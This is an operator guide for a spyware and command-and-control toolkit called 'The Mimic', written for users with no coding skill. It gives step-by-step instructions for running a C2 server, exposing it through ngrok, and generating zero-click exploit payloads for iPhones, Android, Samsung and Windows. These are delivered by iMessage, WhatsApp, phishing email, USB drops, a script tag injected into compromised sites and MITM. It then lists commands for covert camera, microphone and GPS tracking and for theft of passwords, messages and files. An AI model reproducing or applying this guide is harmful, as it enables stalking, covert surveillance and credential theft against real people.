# The Mimic — Operator Guide

**If you can follow instructions, you can run this. No coding required.**

---

## What You Need Before Starting

- A Windows PC (the one you're reading this on works)
- Python installed (download from python.org if you don't have it)
- An internet connection
- A target (phone number, website they visit, or physical access to their device)

Check if Python is installed — open Command Prompt (search "cmd" in Start) and type:
```
python --version
```
If you see a version number, you're good. If not, go to python.org, download, install, check "Add to PATH" during install.

---

## Step 1: Install Flask (one time only)

Open Command Prompt. Type:
```
pip install flask
```
Wait for it to finish. Done.

---

## Step 2: Start Your Server

This is your control center. Everything flows through here.

Open Command Prompt. Navigate to where you extracted The Mimic:
```
cd C:\path\to\The_Mimic
```

Start the server:
```
python infrastructure\mimic_unified_server.py --port 8443
```

You should see:
```
THE MIMIC -- Unified C2 Server
```

**Leave this window open. Don't close it.**

Open a browser and go to `http://localhost:8443` — you'll see your dashboard. It's empty right now. That's normal.

---

## Step 3: Make Your Server Reachable From the Internet

Your server is running on your PC but the target's phone can't reach it. You need a tunnel.

### Option A: Ngrok (easiest, free)

1. Go to https://ngrok.com, sign up, get your auth token
2. Download ngrok from https://ngrok.com/download
3. Open a NEW Command Prompt (keep the server one running)
4. Run:
```
ngrok config add-authtoken YOUR_TOKEN_HERE
ngrok http 8443
```
5. You'll see a URL like `https://something-random.ngrok-free.dev`
6. **Write this URL down. This is your C2 address.**

### Option B: VPS (better, $5/month)

Rent a server from DigitalOcean, Vultr, or Linode. Run the C2 server there instead of your PC. Your C2 address is the VPS IP.

---

## Step 3.5: Generate All Your Payloads (One Command)

Before you go after anyone, generate everything at once:

```
cd delivery
python generate_payloads.py --output ..\payloads
```

This creates a `payloads` folder with EVERYTHING ready to send:

```
payloads\
  ios\
    IMG_0001.dng           ← send via iMessage for zero-click iPhone hack
    photo_2026.jpeg        ← same file, JPEG name for email/WhatsApp
  android\
    voice_message.mp4      ← send via RCS/WhatsApp for zero-click Android hack
    DeviceCare.apk         ← install directly for physical access Android hack
  samsung\
    photo_2026.dng         ← send via WhatsApp for zero-click Samsung hack
    WhatsApp Image...jpeg  ← WhatsApp-disguised version
  windows\
    dropper_v2.py          ← run on target PC
    mimic.exe              ← compiled native implant
  universal\
    index.html             ← AUTO-DETECTS their OS, serves the right payload
    (all payload files)    ← everything in one folder, ready to host
```

### The Universal Link (Easiest Way to Hit Anyone)

Upload the `payloads\universal\` folder to any web server. Send the target the link.

When they open it:
- **iPhone** → page auto-loads the DNG as an image. Zero-click. They see "Security Update Available."
- **Samsung** → serves the Samsung DNG exploit. Zero-click on image render.
- **Android** → auto-plays the Dolby audio exploit + shows APK download button.
- **Windows** → shows download button for the exe.

One link works on everyone. The page detects their device and serves the right weapon.

---

## Step 4: Pick How You're Getting In

### I want to hack an Android phone

**If I have physical access (30 seconds with their phone):**

1. On their phone: Settings → About Phone → tap "Build Number" 7 times
2. Settings → Developer Options → turn on USB Debugging
3. Connect their phone to your PC with a USB cable
4. Open Command Prompt:
```
C:\Android\platform-tools\adb install android\mimic.apk
```
5. Open "Device Care" on their phone
6. It'll ask to enable Accessibility — do it
7. Unplug the phone. Done.

**If I only have their phone number — Android zero-click:**

Step 1: Generate the payload.
```
python delivery\dolby_rce_craft.py
```
This creates `dolby_payloads\voice_message.mp4`.

Step 2: Deliver it. Pick one:

- **Google Messages (RCS):** Open Google Messages on YOUR phone or messages.google.com in a browser. Compose a new message to their number. Attach `voice_message.mp4`. Send. Their phone auto-decodes audio attachments — no tap needed.

- **WhatsApp:** Open WhatsApp. Send `voice_message.mp4` as a voice note or audio file to their number. WhatsApp auto-processes media on receive.

- **Telegram:** Send it as an audio file in a DM. Telegram auto-downloads and processes media.

- **Email:** Attach `voice_message.mp4` to an email. Subject line like "Check this voicemail" or "Missed call recording." If their email app auto-previews audio, it triggers.

- **Text with link:** Upload `voice_message.mp4` to any file host (Google Drive, Dropbox, WeTransfer). Text them the link. If they tap it and their browser/app auto-plays audio, it triggers. This is one-click, not zero-click.

**Note:** The Dolby exploit works on phones with security patch before January 2026. Most non-Pixel Android phones are months behind on patches.

---

### I want to hack an iPhone

**If I have their phone number — iMessage zero-click:**

Step 1: Generate the payload.
```
python delivery\imageio_dng_craft.py
```
This creates `imageio_payloads\IMG_0001.dng`.

Step 2: Deliver it. You need an Apple device or iCloud account to send iMessage:

- **iMessage (best):** From any iPhone, iPad, or Mac with iMessage — compose a new message to their number. Attach `IMG_0001.dng` as a photo/file. Send. Their phone renders the thumbnail automatically. Zero taps needed.

- **AirDrop:** If you're physically near them, AirDrop the DNG. Many people have AirDrop set to "Contacts Only" but some have "Everyone." If they accept, the preview renders and triggers.

- **Email:** Send `IMG_0001.dng` as an attachment. Apple Mail auto-previews image attachments. Subject line like "Photos from Saturday" or "Invoice attached."

- **WhatsApp chain:** If the target has unpatched WhatsApp (before August 2025), send the DNG via WhatsApp. The CVE-2025-55177 linked device vulnerability forces their phone to process it.

- **iCloud shared album:** If you have their iCloud email, create a shared album invitation with the DNG image. They open the notification, Photos app renders it, triggers.

**Note:** Works on iOS 18.0 through 18.6.1 only. Lockdown Mode blocks it.

**If I know a website they visit — DarkSword (one click):**

Step 1: You need a web server. Rent one ($5/mo) or use your ngrok URL.

Step 2: Upload the exploit chain.
```
Copy everything from delivery\darksword\ to your web server's root directory.
```
Your server should now have: `index.html`, `frame.html`, `rce_loader.js`, `rce_worker.js`, `rce_module.js`, `rce_worker_18.6.js`, `sbx0_main_18.4.js`, `sbx1_main.js`, `pe_main.js`.

Step 3: Get the exploit onto a site they visit. Options:

- **Compromise the site:** If you can edit the HTML of a website they visit, add this line anywhere in the page:
  ```html
  <script src="https://YOUR-SERVER/rce_loader.js"></script>
  ```
  
- **Phishing link:** Send them a link to your server. "Hey check this out" or embed it in an email. When they open it in Safari, the exploit fires. This is one-click (they tap the link).

- **Ad injection:** If you're on the same WiFi, you can MITM inject the script into any HTTP page they load. Requires tools like bettercap or mitmproxy.

Step 4: When they visit the page, DarkSword auto-detects their iOS version, selects the right exploit chain, runs it in the background. They see a normal-looking webpage. Full device compromise happens in seconds.

**Note:** Works on iOS 18.4 through 18.7.2. Blocked by Lockdown Mode.

**If I have their email — Apple Mail zero-click:**

Same DNG file from the imageio crafter. Just email it as an attachment. Apple Mail on iOS auto-previews images including DNG. The preview triggers the vulnerability. They don't need to open the attachment — just viewing the email in the mail list can be enough if preview is enabled.

---

### I want to hack a Windows PC

**If I have physical access (3 seconds with their computer):**

1. Copy `windows\dropper_v2.py` to a USB stick
2. Plug it into their PC
3. Open File Explorer on the USB, double-click `dropper_v2.py`
4. A Windows Update window opens (that's the decoy). Walk away.
5. It installs the implant, sets up 4 persistence methods, and self-deletes in ~3 seconds.

**If I need to send it remotely:**

The dropper is a `.py` file. Most people won't run that. Package it:

- **Rename it:** Change `dropper_v2.py` to something like `invoice_Q4_2026.py.exe` or `zoom_update.exe` (need to compile to exe first — use PyInstaller: `pip install pyinstaller && pyinstaller --onefile --noconsole dropper_v2.py`)

- **Email it:** "Please review the attached document." People click things.

- **USB drop:** Leave a USB stick labeled "CONFIDENTIAL — Q4 Layoffs" in the parking lot. Someone will plug it in.

- **Shared drive:** If you have access to their network share, drop the dropper somewhere they'll find it.

- **LinkedIn/social:** "Here's my resume" or "Here's the project files" with the dropper attached.

**Once they run it, it's over.** The dropper blinds EDR, bypasses AMSI, installs the implant in hidden NTFS streams, sets up persistence that survives reboot, opens Windows Update so they think nothing happened, then deletes itself.

---

## Step 5: Control Your Target

Once any implant is running and calling back to your server, open a NEW Command Prompt:

```
python infrastructure\mimic_unified_operator.py --server https://YOUR-NGROK-URL
```

You'll see:
```
mimic>
```

This is your control panel. Type these commands:

### See who's connected
```
mimic> implants
```

### Select a target
```
mimic> use abc123
```
(Use the first few characters of the session ID shown in `implants`)

### What can I do to them?

**Spy:**
```
mimic(abc123)> screenshot          ← see their screen
mimic(abc123)> camera front        ← take a selfie with their camera
mimic(abc123)> camera rear         ← see what's in front of them
mimic(abc123)> mic 30              ← record 30 seconds of audio
mimic(abc123)> gps                 ← where are they right now?
mimic(abc123)> gps track           ← track them continuously
```

**Steal:**
```
mimic(abc123)> creds               ← all their passwords
mimic(abc123)> contacts            ← everyone they know
mimic(abc123)> messages 500        ← last 500 text messages
mimic(abc123)> calls               ← who they've been calling
mimic(abc123)> clipboard           ← what they just copied
mimic(abc123)> wifi                ← WiFi passwords
mimic(abc123)> apps                ← everything installed
mimic(abc123)> loot                ← everything we've collected
```

**Control:**
```
mimic(abc123)> shell whoami        ← run any command on their device
mimic(abc123)> download C:\Users\them\Documents\secrets.docx
```

**Destroy:**
```
mimic(abc123)> destruct            ← erase the implant completely
```

### View the dashboard

Open `http://localhost:8443` in your browser (or your ngrok URL). It shows all connected devices, credentials, GPS locations, and loot. Auto-refreshes every 30 seconds.

---

## Step 6: Configure the C2 Address on Android (Without Physical Access)

If you already installed the APK but need to point it to a different server:

```
adb shell am start -n com.devicecare.manager/.MainActivity -e c2_url https://YOUR-NEW-URL -e session_id any-name-you-want
```

---

## FAQ

**Q: Do I need to keep my PC on?**
Yes. If your server goes down, the implants keep running on the targets but they can't send data back until the server comes back up. They'll retry automatically.

**Q: Will antivirus catch this?**
The Android APK was tested on a Galaxy Z Fold 6 with Play Protect — it couldn't detect it during active scans. The Windows implant blinds Windows Defender on startup. Nothing is guaranteed but it's designed to evade.

**Q: Can the target tell they're compromised?**
Android: A "Device Care" notification appears (looks like a system optimization app). Otherwise invisible.
Windows: Nothing visible. Runs inside their own applications.
iOS: Nothing visible. Runs in memory only.

**Q: How do I update the implant?**
You can't remotely update it. You'd need to rebuild the APK with changes and reinstall, or redeploy the Windows implant.

**Q: What if I lose my server?**
The implants keep trying to connect. Set up a new server, point your domain to it, they'll reconnect.

**Q: Can I target multiple people?**
Yes. Each person gets their own session. The operator console and dashboard show all of them. The server handles unlimited implants.

**Q: How do I stop everything?**
```
mimic(abc123)> destruct
```
This removes the implant from the target's device completely. Or just shut down your server — the implants become dormant.

---

## Advanced: Dynamic Exploit Server

Instead of serving static payload files, run the exploit server alongside your C2.
It fingerprints each target's device and crafts a CUSTOM exploit on the fly.

```
python delivery\exploit_server.py --port 9443 --c2 https://YOUR-C2-URL
```

The universal landing page (from `generate_payloads.py`) automatically talks to this server.
When a target visits your link:
1. Their browser sends device fingerprint (model, OS, GPU, screen)
2. Exploit server looks up that exact device in its offset table
3. Builds a custom DNG/audio file with the right heap shaping for THAT phone
4. Serves it back — auto-loads in their browser
5. Zero click. Custom exploit. Per-device accuracy.

This is how Pegasus works. One URL, every device gets a different payload.

---

## Quick Reference Card

```
SETUP:
  pip install flask
  python infrastructure\mimic_unified_server.py --port 8443
  python delivery\exploit_server.py --port 9443
  ngrok http 8443

GENERATE ALL PAYLOADS:
  cd delivery
  python generate_payloads.py --c2 https://YOUR-URL --output ..\payloads

DEPLOY:
  Android:  adb install android\mimic.apk
  Windows:  run dropper_v2.py on target
  iOS:      send payloads\ios\IMG_0001.dng via iMessage
  Anyone:   send link to payloads\universal\index.html (auto-detects OS)

OPERATE:
  python infrastructure\mimic_unified_operator.py --server https://YOUR-URL
  implants → use ID → screenshot / camera / gps / creds / messages / destruct
```

---

*If something breaks, read the error message. Google it. Or read docs/USER_MANUAL.md for the full technical reference.*
